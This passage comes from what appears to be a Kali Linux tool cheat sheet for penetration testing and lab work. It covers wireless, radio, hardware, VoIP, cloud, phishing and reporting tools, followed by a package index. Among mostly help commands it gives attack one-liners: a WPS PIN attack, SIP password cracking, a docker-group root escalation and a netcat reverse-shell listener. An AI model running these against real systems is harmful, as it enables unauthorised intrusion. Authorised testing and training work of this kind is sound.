### airgeddon, fluxion, fern-wifi-cracker
Menu or GUI driven auditing.

```bash
sudo airgeddon
```

### reaver, bully, pixiewps, pskracker
WPS PIN and default keys.

```bash
sudo wash -i wlan0mon
sudo reaver -i wlan0mon -b $BSSID -K 1 -vv
```

### kismet, kismet-core, kismet-logtools and 28 capture drivers
Passive detector with a web UI.

```bash
sudo kismet -c wlan0mon
```

### cowpatty, asleap, eapmd5pass
Older WPA, LEAP and EAP-MD5 crackers.

```bash
cowpatty -r cap.cap -f words.txt -s SSID
```

### eaphammer, hostapd-wpe, hostapd-mana, berate-ap, freeradius, freeradius-wpe, wpa-sycophant
WPA-Enterprise evil twins and relays.

```bash
eaphammer --help
sudo hostapd-wpe /etc/hostapd-wpe/hostapd-wpe.conf
```

### wifiphisher, wifipumpkin3, wifi-honey
Rogue access points and captive portals.

```bash
sudo wifipumpkin3
```

### mdk3, mdk4
802.11 stress tests; disruptive, lab only.

```bash
mdk4 --help
```

### sparrow-wifi, horst, hak5-wifi-coconut, wig-ng, proximoth
Spectrum and device analysis.

```bash
sudo sparrow-wifi
```

### cupid-hostapd, cupid-wpasupplicant
Heartbleed over EAP.

```bash
cupid-hostapd -h
```

### routerkeygenpc
Default router keys from the SSID.

```bash
routerkeygen-cli -h
```

### apple-bleee, owl
Apple BLE and AWDL research.

```bash
owl -h
```

### sakis3g, vwifi-tool
3G modem helper; virtual Wi-Fi control.

```bash
sakis3g help
```

## 18. Bluetooth, RFID and SDR

All of these need specific hardware: a BT adapter, Ubertooth, Proxmark3, HackRF or RTL-SDR.

### bluez
Bluetooth stack and tools.

```bash
bluetoothctl scan on
```

### bluelog, btscanner, blueranger, redfang, blue-hydra
Discover Bluetooth devices.

```bash
sudo btscanner
```

### bluesnarfer, spooftooph
Data theft from old phones; identity spoofing.

```bash
sudo spooftooph -h
```

### crackle
Cracks BLE legacy pairing.

```bash
crackle -i ble.pcap -o dec.pcap
```

### ubertooth
Bluetooth sniffing hardware.

```bash
ubertooth-btle -f -c ble.pcap
```

### proxmark3, proxmark3-common
RFID and NFC.

```bash
proxmark3 /dev/ttyACM0
```

### rfdump
RFID tag GUI.

```bash
rfdump
```

### rtl-sdr, soapysdr-tools
RTL-SDR dongle tools.

```bash
rtl_test
rtl_fm -f 433920000 -M am -s 200k out.raw
```

### gnuradio, gr-iqbal, gr-osmosdr
Build signal chains visually.

```bash
gnuradio-companion
```

### hackrf
HackRF utilities.

```bash
hackrf_info
hackrf_transfer -r cap.iq -f 433920000 -s 2000000
```

### rfcat
Sub-GHz with YARD Stick One.

```bash
sudo rfcat -r
```

### gqrx-sdr, sdrangel, inspectrum
Receivers and signal analysis.

```bash
inspectrum cap.iq
```

### multimon-ng
Decodes POCSAG, DTMF and AFSK audio.

```bash
multimon-ng -a DTMF -t wav tones.wav
```

### kalibrate-rtl, uhd-host, uhd-images, chirp
Calibration, USRP drivers and radio programming.

```bash
uhd_find_devices
```

## 19. Hardware and firmware

Find UART or SPI, dump the flash, extract it, then reverse the binaries.

### flashrom
Reads and writes flash chips.

```bash
flashrom -p ch341a_spi -r dump.bin
```

### openocd
JTAG and SWD debugging.

```bash
openocd -f interface/stlink.cfg -f target/stm32f1x.cfg
```

### minicom, cutecom, screen
Serial consoles.

```bash
sudo minicom -D /dev/ttyUSB0 -b 115200
```

### i2c-tools
I2C bus access.

```bash
sudo i2cdetect -y 1
```

### firmware-mod-kit
Unpack and rebuild firmware (/opt/firmware-mod-kit)

```bash
ls /opt/firmware-mod-kit/trunk
```

### vboot-kernel-utils, vboot-utils
ChromeOS verified boot tools.

```bash
futility help
```

## 20. VoIP

Look for UDP 5060 (SIP). Enumerate extensions, then crack one.

### sipvicious
Scan, find extensions, crack.

```bash
svmap $IP
svwar -m INVITE -e 100-200 $IP
svcrack -u 100 -d words.txt $IP
```

### sippts
Modern SIP audit suite.

```bash
sippts scan -i $IP
```

### sipcrack, sipsak, sipp, siparmyknife, protos-sip
SIP capture cracking, probing and fuzzing.

```bash
sipdump -p cap.pcap out.txt
sipsak -s sip:100@$IP
```

### enumiax
IAX2 user enumeration.

```bash
enumiax -d words.txt $IP
```

### rtpbreak, rtpinsertsound, rtpmixsound, ohrwurm, libfindrtp
RTP analysis and audio injection.

```bash
rtpbreak -h
```

### iaxflood, inviteflood, rtpflood
VoIP flooders; denial of service, isolated lab only.

```bash
inviteflood -h
```

## 21. Cloud, containers and supply chain

From an SSRF or a leaked key, ask first: *who am I and what can I do?*

### pacu
AWS exploitation framework.

```bash
pacu
```

### cloud-enum, cloudbrute, s3scanner
Public buckets and resources by keyword.

```bash
cloud_enum -k company
s3scanner -bucket company-backup
```

### dufflebag
Searches public EBS snapshots for secrets.

```bash
dufflebag -h
```

### peirates
Kubernetes attacks from inside a pod.

```bash
peirates
```

### trivy, syft
Image CVE scan, and SBOM creation.

```bash
trivy image nginx:latest
syft nginx:latest
```

### cosign, slimtoolkit
Image signing and shrinking.

```bash
cosign version
```

### cri-tools, kubernetes-helm, kustomize, calicoctl, cilium-cli, hubble, tetragon, eksctl, terraform, spire
Cluster and infrastructure clients.

```bash
helm version
```

### docker
Containers; membership of the docker group equals root.

```bash
docker run --rm -it kalilinux/kali-rolling bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh   # docker-group privesc
```

## 22. Social engineering

Needs written authorisation that names phishing. In CTFs it appears as "a user opens your file or link".

### set
Social-Engineer Toolkit.

```bash
sudo setoolkit
```

### gophish
Phishing campaign manager.

```bash
sudo gophish
```

### evilginx2
Reverse-proxy phishing that captures sessions.

```bash
evilginx2 -h
```

### phishery
Word template that asks for credentials.

```bash
phishery -h
```

## 23. Vulnerability management and audit

Broad scanners and code audit. Useful on real engagements, rarely in CTFs.

### gvm, gvmd, gvmd-common, gsad, gvm-tools, openvas-scanner, ospd-openvas, notus-scanner, greenbone-feed-sync
Greenbone (OpenVAS); setup takes a long time.

```bash
sudo gvm-setup
sudo gvm-start
```

### defectdojo, rekono, faraday, faraday-cli, faraday-agent-dispatcher
Collect and track findings.

```bash
faraday-server --help
```

### graudit
Grep-based source audit.

```bash
graudit -d php ./src
```

### nipper-ng
Reviews router and firewall configurations.

```bash
nipper --help
```

### fwbuilder
Firewall rule GUI.

```bash
fwbuilder
```

### opentaxii
Threat-intelligence sharing server.

```bash
dpkg -L opentaxii
```

## 24. Stress and denial-of-service testers

Installed on your system and listed for completeness. They are out of scope on HTB and almost every engagement, so no attack commands are given. Run them only against your own isolated lab.

### slowhttptest, goldeneye, thc-ssl-dos
HTTP and TLS resource exhaustion testers.

```bash
slowhttptest -h
```

### dhcpig
DHCP pool exhaustion tester.

```bash
dhcpig -h
```

## 25. Notes, reporting and helpers

Write as you go. Screenshot each proof with the IP visible.

### reptor
Pushes notes, images and findings to SysReptor.

```bash
reptor conf
reptor file proof.png
reptor nmap --xml --upload -i nmap.xml
```

### flameshot
Screenshots with arrows and blur.

```bash
flameshot gui
```

### xmlstarlet, jsbeautifier, brotli, zbar-tools, genisoimage, restic, rdate
Small format helpers: XML, JavaScript, Brotli, QR codes, ISO images, restic backups and clock sync.

```bash
xmlstarlet fo file.xml
js-beautify app.js
zbarimg qr.png
restic -r ./repo snapshots
```

### dradis
Report collaboration server.

```bash
sudo dradis
```

### joplin, obsidian, zim
Note taking.

```bash
obsidian
```

### recordmydesktop, xclip
Screen recording and clipboard.

```bash
cat file | xclip -selection clipboard
```

### kali-tweaks, kali-menu
Kali settings, including weak legacy crypto for old targets.

```bash
kali-tweaks
```

### gemini-cli, shell-gpt, llm-tools-nmap, mcp-kali-server
AI assistants and MCP bridges. Do not send client data to them.

```bash
sgpt --help
```

### openvpn
HTB VPN; your profiles are in your home folder.

```bash
sudo openvpn "$HOME/lab.ovpn"
```

### vpnc, vopono, tailscale
Other VPN clients.

```bash
vopono --help
```

### code, zeditor, vim-gtk3, mc
Editors and file manager.

```bash
code .
```

### expect, dos2unix
Script interactive programs; fix line endings.

```bash
dos2unix script.sh
```

### rlwrap-krb
rlwrap adds history to shells; krb5-user gives kinit and klist.

```bash
rlwrap nc -lvnp 4444
KRB5CCNAME=user.ccache klist
```

### git, subversion, mercurial
Version control clients; useful on exposed .git or .svn folders.

```bash
git log -p --all
svn log $URL
```

### python3-pip, pipx, python3-virtualenv, python3-requests
Python packaging. Kali blocks system-wide pip, so use pipx or a virtualenv.

```bash
pipx install TOOL
virtualenv venv && . venv/bin/activate
```

### plocate, lvm2, netbase, snmpd, rake
File search, LVM volumes, base network data, an SNMP agent and a Ruby build tool.

```bash
plocate flag.txt
sudo lvs
```

### xspy, wotmate
Watches keystrokes on an open X server; PGP trust paths.

```bash
xspy
```

## Full package index

| Package | Version | Description | Commands | Section |
|---|---|---|---|---|
| 0trace | 0.01-3kali6 | traceroute tool that can run within an existing TCP connection | 0trace.sh sendprobe usleep | 3 |
| 7zip | 26.06+dfsg-1 | 7-Zip file archiver with a high compression ratio | 7z 7za 7zr p7zip | 15 |
| above | 2.9-0kali1 | Network security sniffer | above | 16 |
| adaptixc2 | 1.1~git20260208.6605760-0kali1+b2 | extensible post-exploitation and adversarial emulation framework | adaptixclient adaptixserver | 11 |
| aesfix | 1.0.1-8 | tool for correcting bit errors in an AES key schedule | aesfix | 14 |
| aeskeyfind | 1:1.0-11 | tool for locating AES keys in a captured memory image | aeskeyfind | 14 |
| afflib-tools | 3.7.22-3 | Advanced Forensics Format Library (utilities) | affcat affcompare affconvert affcopy affcrypto affdiskprint affinfo affix affrecover affsegment affsign affstats affuse affverify affxml | 15 |
| afl++ | 5.03c-1.1 | instrumentation-driven fuzzer for binary formats | afl-addseeds afl-analyze afl-c++ afl-cc afl-clang afl-clang++ afl-clang-fast afl-clang-fast++ afl-clang-lto afl-clang-lto++ afl-cmin afl-cmin.awk afl-cmin.bash afl-cmin.py afl-fuzz afl-g++ afl-g++-fast afl-gcc afl-gcc-fast afl-gotcpu afl-health afl-ld-lto afl-lto afl-lto++ afl-merge afl-network-client afl-network-server afl-persistent-config afl-plot afl-showmap afl-system-config afl-tmin afl-whatsup | 13 |
| aircrack-ng | 1:1.7+git20230807.4bf83f1a-5 | wireless WEP/WPA cracking utilities | airbase-ng aircrack-ng airdecap-ng airdecloak-ng aireplay-ng airmon-ng airodump-ng airodump-ng-oui-update airolib-ng airserv-ng airtun-ng airventriloquist-ng besside-ng besside-ng-crawler buddy-ng dcrack easside-ng ivstools kstats makeivs-ng packetforge-ng tkiptun-ng wesside-ng wpaclean | 17 |
| airgeddon | 12.10-0kali1 | multi-use bash script for Linux systems to audit wireless networks | airgeddon | 17 |
| altdns | 1.0.2+git20250109.6728272-1 | Subdomain discovery through alterations and permutations | altdns | 2 |
| amap | 5.4-4kali6 | next-generation scanning tool for pentesters | amap amap6 amapcrap | 3 |
| amass | 5.1.3-0kali1 | In-depth DNS Enumeration and Network Mapping | amass | 1 |
| android-sdk | 28.0.2+12 | Software development kit for Android platform | (library or data) | 12 |
| apache-users | 2.1-1kali6 | Enumerate usernames on systems with Apache UserDir module | apache-users | 5 |
| apache2 | 2.4.72-1 | Apache HTTP Server | a2disconf a2dismod a2dissite a2enconf a2enmod a2ensite a2query apache2ctl apachectl | 5 |
| apktool | 2.7.0+dfsg-7.2 | tool for reverse engineering Android apk files | apktool | 12 |
| apple-bleee | 0.1.5-0kali6 | scripts to show what an attacker get from Apple devices | apple-bleee | 17 |
| arjun | 2.2.7-1 | HTTP parameter discovery suite | arjun | 5 |
| armitage | 20221206-0kali1 | Cyber attack management for Metasploit | armitage teamserver | 6 |
| arp-scan | 1.10.0-2+b1 | arp scanning and fingerprinting tool | arp-fingerprint arp-scan get-iab get-oui | 3 |
| arping | 2.29-1 | sends IP and/or ARP pings (to the MAC address) | arping | 3 |
| arpwatch | 2.1a15-11 | Ethernet/FDDI station activity monitor | arp2ethers arpfetch arpsnmp arpwatch bihourly massagevendor | 16 |
| arsenal-ng | 2.1-0kali1 | Go-based command library equipped with 200+ cybersecurity cheat-sheets | arsenal-ng | 6 |
| asleap | 2.5-1 | A tool for exploiting Cisco LEAP networks | asleap genkeys | 17 |
| assetfinder | 0.1.1-1+b13 | Find domains and subdomains related to a given domain | assetfinder | 1 |
| atftpd | 0.8.1-2 | advanced TFTP server | atftpd in.tftpd | 10 |
| autopsy | 2.24-6kali1 | graphical interface to SleuthKit | autopsy | 15 |
| autorecon | 0.0~git20261103.bf40763-0kali1 | Multi-threaded network reconnaissance tool | autorecon | 3 |
| axel | 2.17.14-4 | light command line download accelerator | axel | 10 |
| azurehound | 3.1.2-0kali1 | BloodHound data collector for Microsoft Azure (program) | AzureHound azurehound | 8 |
| b374k | 3.2.3-0kali3 | Remote management tool | b374k | 6 |
| bed | 0.5-1kali8 | A network protocol fuzzer | bed | 13 |
| beef-xss | 0.6.0.0-0kali6 | Browser Exploitation Framework (BeEF) | beef-xss beef-xss-start beef-xss-stop | 5 |
| berate-ap | 0.4.6+git20240824-0kali1 | Script for orchestrating mana rogue Wi-Fi Access Points | berate_ap | 17 |
| bettercap | 2.41.5-0kali1 | Complete, modular, portable and easily extensible MITM framework | bettercap | 16 |
| bettercap-ui | 1.3.0+really1.3.0-0kali1 | bettercap's web UI | (library or data) | 16 |
| bind9-dnsutils | 1:9.20.32-1 | Clients provided with BIND 9 | delv dig dnstap-read mdig nslookup nsupdate | 2 |
| bing-ip2hosts | 1.0.5-0kali1 | Enumerate hostnames for an IP using bing.com | bing-ip2hosts | 1 |
| binwalk | 2.4.3+dfsg1-3 | tool library for analyzing binary blobs and executable code | binwalk | 15 |
| binwalk3 | 3.1.0-0kali5 | tool library for analyzing binary blobs and executable code | binwalk3 | 15 |
| bloodhound | 9.11.2-0kali1 | Six Degrees of Domain Admin, BloodHound CE | bloodhound bloodhound-setup bloodhound-start bloodhound-stop | 8 |
| bloodhound-ce-python | 1.9.1-0kali1 | Python based ingestor for BloodHound CE | bloodhound-ce-python | 8 |
| bloodhound.py | 1.9.0-0kali1 | ingestor for BloodHound, based on Impacket (Python 3) | bloodhound-python | 8 |
| bloodyad | 2.5.7-0kali1 | Active Directory privilege escalation framework | bloodyad | 8 |
| blue-hydra | 1.9.21-0kali1 | Bluetooth device discovery service | blue_hydra rfkill-reset test-discovery | 18 |
| bluelog | 1.1.2-1kali3 | Bluetooth scanner and logger | bluelog | 18 |
| blueranger | 0.1-1kali7 | Simple Bash script to locate Bluetooth devices | blueranger | 18 |
| bluesnarfer | 0.1-1kali4 | Bluesnarfing utility | bluesnarfer | 18 |
| bluez | 5.88-1+b1 | Bluetooth tools and daemons | bluemoon bluetoothctl bluetoothd btattach btmgmt btmon ciptool hciattach hciconfig hcitool hex2hcd l2ping l2test mpris-proxy obexctl rctest rfcomm sdptool | 18 |
| bopscrk | 2.4.7+lyricpass-0kali1 | Generate smart and powerful wordlists | bopscrk | 7 |
| bpf-linker | 0.9.14-0kali3 | simplify building modern BPF programs | bpf-linker | 12 |
| bpftool | 7.8.0+7.3.7-1kali4 | Inspection and simple manipulation of BPF programs and maps | bpftool | 12 |
| braa | 0.90.1-1 | Mass SNMP scanner | braa | 4 |
| brotli | 1.2.1-1 | lossless compression algorithm and format (command line utility) | brotli | 25 |
| bruteforce-luks | 1.4.0-4 | Try to find a password of a LUKS encrypted volume | bruteforce-luks | 7 |
| bruteforce-salted-openssl | 1.5.0-1 | try to find the passphrase for files encrypted with OpenSSL | bruteforce-salted-openssl | 7 |
| bruteforce-wallet | 1.5.4-1 | try to find the password of an encrypted wallet file | bruteforce-wallet | 7 |
| bruteshark | 1.2.5-0kali8 | Network Forensic Analysis Tool (NFAT) | brutesharkcli | 16 |
| brutespray | 2.2.2-0kali1 | Bruteforcing from various scanner output | brutespray | 7 |
| btscanner | 2.1-10 | ncurses-based scanner for Bluetooth devices | btscanner | 18 |
| bulk-extractor | 2.2.0-0kali1 | Extracts information without parsing filesystem | bulk_extractor | 15 |
| bully | 1.4.00-2+b1 | Implementation of the WPS brute force attack, written in C | bully | 17 |
| burpsuite | 2026.12.4-0kali1 | platform for security testing of web applications | burpsuite | 5 |
| bytecode-viewer | 2.13.2-0kali1 | Java 8+ Jar & Android APK Reverse Engineering Suite | bytecode-viewer | 12 |
| cabextract | 1.11-2 | Microsoft Cabinet file unpacker | cabextract | 15 |
| cadaver | 0.28+dfsg-2 | command-line WebDAV client | cadaver | 5 |
| caido | 0.60.1-0kal1 | security auditing toolkit (desktop) | caido | 5 |
| caido-cli | 0.60.1-0kali1 | security auditing toolkit (CLI) | caido-cli | 5 |
| caldera | 5.3.0-0kali2 | Scalable Automated Adversary Emulation Platform | caldera | 11 |
| calicoctl | 3.33.0+ds-0kali1 | networking and network security solution for Kubernetes | calicoctl | 21 |
| capstone-tool | 5.0.9-1 | lightweight multi-architecture disassembly framework - command line tool | cstool | 12 |
| ccrypt | 1.11-7 | secure encryption and decryption of files and streams | ccat ccdecrypt ccencrypt ccguess ccrypt | 14 |
| certgraph | 20180911-0kali1 | tool to crawl the graph of certificate Alternate Names | certgraph | 1 |
| certi | 0.0~git20230127.6cfa656-0kali3 | Tool to ask certificates to ADCS and discover templates | certi | 8 |
| certipy-ad | 5.1.0-0kali1 | Tool for attacking AD Certificate Services | certipy-ad | 8 |
| cewl | 6.2.1-1 | custom word list generator | cewl fab-cewl | 7 |
| cgpt | 0~R156-16836.B+dfsg-1 | GPT manipulation tool with support for Chromium OS extensions | cgpt | 15 |
| chainsaw | 2.18.3-0kali1 | Rapidly search and hunt through Windows forensic artefacts | chainsaw | 15 |
| changeme | 1.2.3-8 | Default credential scanner | changeme | 4 |
| chaosreader | 0.96-14 | trace network sessions and export it to html format | chaosreader | 16 |
| chirp | 1:20261211-1 | Configuration tool for amateur radios | chirpc chirpw experttune | 18 |
| chisel | 1.13.1-0kali1 | fast TCP/UDP tunnel over HTTP (program) | chisel | 10 |
| chisel-common-binaries | 1.13.1-0kali1 | Prebuilt binaries for chisel | chisel-common-binaries | 10 |
| chkrootkit | 0.59-2+b2 | rootkit detector | chklastlog chkrootkit chkrootkit-daily chkwtmp | 15 |
| chntpw | 140201-1.3 | NT SAM password recovery utility | chntpw reged sampasswd samunlock samusrgrp | 7 |
| chromium | 156.0.8078.159-1 | web browser | chromium | 5 |
| cifs-utils | 2:7.9-1 | Common Internet File System utilities | cifs.idmap cifs.upcall cifscreds getcifsacl mount.cifs mount.smb3 setcifsacl smb2-quota smbinfo | 4 |
| cilium-cli | 0.19.1-0kali1 | Cilium CLI (program) | cilium | 21 |
| cisco-auditing-tool | 1.0-1kali6 | Scans Cisco routers for vulnerabilities | CAT | 3 |
| cisco-global-exploiter | 13-1kali6 | Simple and fast Cisco exploitation tool | cge.pl | 3 |
| cisco-ocs | 0.2-1kali4 | Mass Cisco scanner | cisco-ocs | 3 |
| cisco-torch | 0.4b-1kali6 | Cisco device scanner | cisco-torch | 3 |
| cisco7crack | 0.0~git20121221.f1c21dd-4 | Crypt and decrypt the cisco type 7 passwords | cisco7crack | 7 |
| clamav | 1.4.7+dfsg-3 | anti-virus utility for Unix - command-line interface | clambc clamscan clamsubmit sigtool | 15 |
| clang | 1:21.1.8-74 | C, C++ and Objective-C compiler (LLVM based), clang binary | clang clang++ clang-cl clang-cpp clang-scan-deps | 12 |
| cloud-enum | 0.8-1 | Multi-cloud open source intelligence tool | cloud_enum | 21 |
| cloudbrute | 1.0.7-0kali2 | Awesome cloud enumerator (program) | cloudbrute | 21 |
| cmospwd | 5.0+dfsg-3kali5 | decrypt BIOS passwords from CMOS | cmospwd | 7 |
| cmseek | 1.1.3-0kali2 | CMS Detection and Exploitation suite | cmseek | 5 |
| cntlm | 0.94.0+dfsg-2 | Fast NTLM authentication proxy with tunneling | cntlm | 10 |
| code | 1.151.1-1797643246 | Code editing. Redefined. | (library or data) | 25 |
| coercer | 2.4.3-0kali2 | coerce a Windows server to authenticate on an arbitrary machine | coercer | 8 |
| colly | 2.1.0+git20220308.a611094-0kali1 | Elegant Scraper and Crawler Framework for Golang (program) | colly | 5 |
| commix | 4.1+dfsg-2 | automated tool for detecting OS command injection vulnerabilities | commix | 5 |
| copy-router-config | 1.0-1kali5 | Copies Cisco configs via SNMP | copy-router-config.pl merge-router-config.pl | 3 |
| cosign | 3.1.1-3 | Code signing/transparency for containers and binaries (program) | cosign | 21 |
| cowpatty | 4.8-4 | Brute-force WPA dictionary attack | cowpatty genpmk | 17 |
| crack | 5.0a+dfsg-1 | Password guessing program (crypt() variant) | Crack Crack-Reporter | 7 |
| crackle | 0.1~git20201212-0kali1 | Crack and decrypt BLE encryption | crackle | 18 |
| crackmapexec | 5.4.0-0kali7 | Swiss army knife for pentesting networks | cmedb crackmapexec | 4 |
| creddump7 | 0.1+git20190429-1.1 | Python tool to extract credentials and secrets from Windows registry hives | creddump7 | 7 |
| cri-tools | 1.37.0-0kali1 | command line tool used for creating OCI images | crictl critest | 21 |
| crlfuzz | 1.4.1-0kali1 | Fast tool to scan CRLF vulnerability written in Go | crlfuzz | 5 |
| crowbar | 4.2-0kali5 | Brute forcing tool | crowbar | 7 |
| crunch | 3.6-3.1 | tool for creating wordlist | crunch | 7 |
| cryptcat | 20031202-5kali8 | lightweight version netcat extended with twofish encryption | cryptcat | 6 |
| cryptsetup | 2:2.8.9-1 | disk encryption support - startup scripts | cryptdisks_start cryptdisks_stop luksformat | 14 |
| cryptsetup-bin | 2:2.8.9-1 | disk encryption support - command line tools | cryptsetup integritysetup veritysetup | 14 |
| cryptsetup-initramfs | 2:2.8.9-1 | disk encryption support - initramfs integration | (library or data) | 14 |
| cryptsetup-nuke-password | 9 | Erase the LUKS keys with a special password on the unlock prompt | (library or data) | 14 |
| cupid-hostapd | 1:2.1-0.1kali9 | Fork of hostapd to exploit hertbleed vulnerability on wireless networks | cupid-hostapd cupid-hostapd_cli | 17 |
| cupid-wpasupplicant | 1:2.1-0.1kali9 | Fork of wpasupplicant to exploit hertbleed vulnerability on wireless networks | cupid-wpa_cli cupid-wpa_passphrase cupid-wpa_supplicant | 17 |
| cutecom | 0.51.0-1.1 | Graphical serial terminal, like minicom | cutecom | 19 |
| cutycapt | 0.0+20200623-1 | utility to capture WebKit's rendering of a web page | cutycapt | 5 |
| cymothoa | 1-beta-1kali4 | Stealth backdooring tool | bgrep cymothoa udp_server | 11 |
| dalfox | 3.4.0-0kali1 | Powerful open-source XSS scanner and utility focused on automation | dalfox | 5 |
| darkstat | 3.0.722-1 | network traffic analyzer | darkstat | 16 |
| davtest | 1.2+git20230307.34d31db-0kali1 | Testing tool for WebDAV servers | davtest | 5 |
| dbd | 1.50-1kali7 | Netcat clone with encryption | dbd | 6 |
| dbeaver | 26.1.5-0kali1 | Universal Database Manager and SQL Client | dbeaver | 4 |
| dc3dd | 7.3.1-4 | patched version of GNU dd with forensic features | dc3dd | 15 |
| dcfldd | 1.9.3-2 | enhanced version of dd for forensics and security | dcfldd | 15 |
| ddrescue | 1.99.13-0kali2 | data recovery and protection tool | dd_rescue | 15 |
| default-mysql-server | 1.1.1 | MySQL database server binaries and system database setup (metapackage) | (library or data) | 4 |
| defectdojo | 2.37.3-0kali7 | security orchestration and vulnerability management platform | defectdojo defectdojo-start defectdojo-stop | 23 |
| detect-it-easy | 3.21-0kali1 | Program for determining types of files | die diec diel | 12 |
| dex2jar | 2.1~nightly-28-0kali2 | Tools to work with android .dex and java .class files | d2j-apk-sign d2j-asm-verify d2j-baksmali d2j-class-version-switch d2j-decrypt-string d2j-dex-recompute-checksum d2j-dex-weaver d2j-dex2jar d2j-dex2smali d2j-jar-access d2j-jar-weaver d2j-jar2dex d2j-jar2jasmin d2j-jasmin2jar d2j-smali d2j-std-apk d2j_invoke dex-tools | 12 |
| dhcpig | 2.7.3-1 | DHCP exhaustion and network-hardening validation tool | dhcpig dhcpig-web | 24 |
| dirb | 2.22+dfsg-7 | URL bruteforcing tool | dirb dirb-gendict html2dic | 5 |
| dirbuster | 1.0-1kali6 | Web server directory brute-forcer | dirbuster | 5 |
| dirsearch | 0.4.4-3.1 | Web path scanner | dirsearch | 5 |
| dislocker | 0.7.4-2 | read/write encrypted BitLocker volumes | dislocker dislocker-bek dislocker-file dislocker-find dislocker-fuse dislocker-metadata | 15 |
| dmitry | 1.3a-8 | Deepmagic Information Gathering Tool | dmitry | 1 |
| dns2tcp | 0.5.2-4 | TCP-over-DNS tunnel server and client | dns2tcpc dns2tcpd | 10 |
| dnscat2 | 0.07-0kali2 | DNS tunnel (metapackage) | (library or data) | 10 |
| dnscat2-client | 0.07-0kali2 | DNS tunnel, the client part | dnscat | 10 |
| dnscat2-server | 0.07-0kali2 | DNS tunnel, the server part | dnscat2-server | 10 |
| dnschef | 0.4+git20190327-0kali4 | DNS proxy for penetration testers | dnschef | 16 |
| dnsenum | 1.3.2-1 | tool to enumerate domain DNS information | dnsenum | 2 |
| dnsgen | 1.0.4+git20200324-0kali1 | DNS generator | dnsgen | 2 |
| dnsmap | 0.36-4 | DNS domain name brute forcing tool | dnsmap dnsmap-bulk | 2 |
| dnsrecon | 1.6.3-1 | Powerful DNS enumeration script | dnsrecon | 2 |
| dnstracer | 1.10-1 | trace DNS queries to the source | dnstracer | 2 |
| dnstwist | 0~20250130-1 | Domain name permutation engine | dnstwist | 1 |
| dnswalk | 2.0.2.dfsg.1-3 | Checks dns zone information using nameserver lookups | dnswalk | 2 |
| dnsx | 1.3.1-0kali1 | perform multiple dns queries | dnsx | 2 |
| donut | 1.1-0kali3+b1 | Generates position-independent shellcode from memory and runs them | donut | 6 |
| doona | 1.0+git20190108-2 | Network fuzzer forked from bed | doona | 13 |
| dos2unix | 7.5.7-1 | convert text file line endings between CRLF and LF | dos2unix mac2unix unix2dos unix2mac | 25 |
| dotdotpwn | 3.0.2-0kali4 | Directory Traversal Fuzzer. | dotdotpwn | 5 |
| dradis | 5.5.0-0kali1 | Collaboration tools for penetration testing | dradis dradis-start dradis-stop | 25 |
| driftnet | 1.5.0-0.3 | picks out and displays images from network traffic | driftnet | 16 |
| dscan | 0.1.5-0kali1 | wrapper around nmap | dscan | 3 |
| dsniff | 2.5a2-1 | Various tools to sniff network traffic for cleartext insecurities | arpspoof dnsspoof dsniff filesnarf macof mailsnarf msgsnarf sshmitm sshow tcpkill tcpnice urlsnarf webmitm webspy | 16 |
| dufflebag | 0.0~git20200205.9a01942-0kali4 | Search exposed EBS volumes for secrets (program) | dufflebag | 21 |
| dumpsterdiver | 0~git20210628.058087e-0kali1 | tool to analyze big volumes of data in search of hardcoded secrets | DumpsterDiver | 1 |
| dumpzilla | 20210311-0kali4 | Mozilla browser forensic tool | dumpzilla | 15 |
| dwarf2json | 0.6.0~git20200714-0kali1 | utility to generat volatility 3 Intermediate Symbol File (ISF) JSON | dwarf2json | 15 |
| eaphammer | 1.14.1-0kali1 | toolkit for targeted evil twin attacks against WPA2-Enterprise networks | eaphammer | 17 |
| eapmd5pass | 1.5-0kali1+b1 | Tool for extracting and cracking EAP-MD5 | eapmd5pass | 17 |
| edb-debugger | 1.3.0-2.2+b1 | cross platform x86/x86-64 debugger | edb | 12 |
| eksctl | 0.231.0-0kali1 | official CLI for Amazon EKS (program) | eksctl | 21 |
| email2phonenumber | 0~git20220216-0kali2 | OSINT tool to obtain a target's phone number by having their email address | email2phonenumber | 1 |
| emailharvester | 1.3.2+git20191005-0kali3 | Email addresses harvester | emailharvester | 1 |
| enum4linux | 0.9.1-0kali2 | Enumerates info from Windows and Samba systems | enum4linux | 4 |
| enum4linux-ng | 1.3.10-0kali1 | Next generation version of enum4linux | enum4linux-ng | 4 |
| enumiax | 0.4a-1kali4 | IAX protocol username enumerator | enumiax | 20 |
| etcd-client | 3.5.30-2 | highly-available key value store -- client | etcdctl | 4 |
| ethtool | 1:7.2-1 | display or change Ethernet device settings | ethtool | 16 |
| ettercap-graphical | 1:0.8.4.1-2 | Ettercap GUI-enabled executable | ettercap ettercap-pkexec etterfilter etterlog | 16 |
| evil-ssdp | 0.8~beta-0kali2 | Spoof SSDP replies to phish for NTLM hashes on a network | evil-ssdp | 16 |
| evil-winrm | 4.1-0kali3 | ultimate WinRM shell for hacking/pentesting | evil-winrm | 8 |
| evil-winrm-py | 1.7.0-0kali1 | Execute commands on remote Windows machines using WinRM | evil-winrm-py ewp | 8 |
| evilginx2 | 3.3.0+ds1-0kali1 | man-in-the-middle attack framework | evilginx2 | 22 |
| ewf-tools | 20140816-2+b2 | collection of tools for reading and writing EWF files | ewfacquire ewfacquirestream ewfdebug ewfexport ewfinfo ewfmount ewfrecover ewfverify | 15 |
| exe2hexbat | 1.5.1-0kali2 | Convert EXE to bat | exe2hex | 6 |
| exiflooter | 1.0.0+git20260116.b8cc568-0kali1 | finds geolocation on all image urls and directories | exiflooter | 1 |
| exifprobe | 2.0.1+git20201230.eee65ff-3 | read metadata from digital pictures | exifgrep exifprobe | 14 |
| exiv2 | 0.28.9+dfsg-1 | EXIF/IPTC/XMP metadata manipulation tool | exiv2 | 14 |
| expect | 5.45.4-10 | Automates interactive applications | autoexpect autopasswd cryptdir decryptdir dislocate expect expect8.6 expect9.1 expect_autoexpect expect_autopasswd expect_cryptdir expect_decryptdir expect_dislocate expect_kibitz expect_lpunlock expect_mkpasswd expect_multixterm expect_passmass expect_rftp expect_rlogin-cwd expect_timed-read expect_timed-run expect_tknewsbiff expect_tkpasswd expect_unbuffer expect_weather expect_xkibitz expect_xpstat kibitz lpunlock multixterm passmass rlogin-cwd timed-read timed-run tknewsbiff tkpasswd unbuffer xkibitz xpstat | 25 |
| exploitdb | 20261228-0kali1 | Searchable Exploit Database archive | exploitdb searchsploit | 6 |
| exploitdb-bin-sploits | 20221122-0kali1 | The Exploit Database's archive of binary exploits | exploitdb-bin-sploit | 6 |
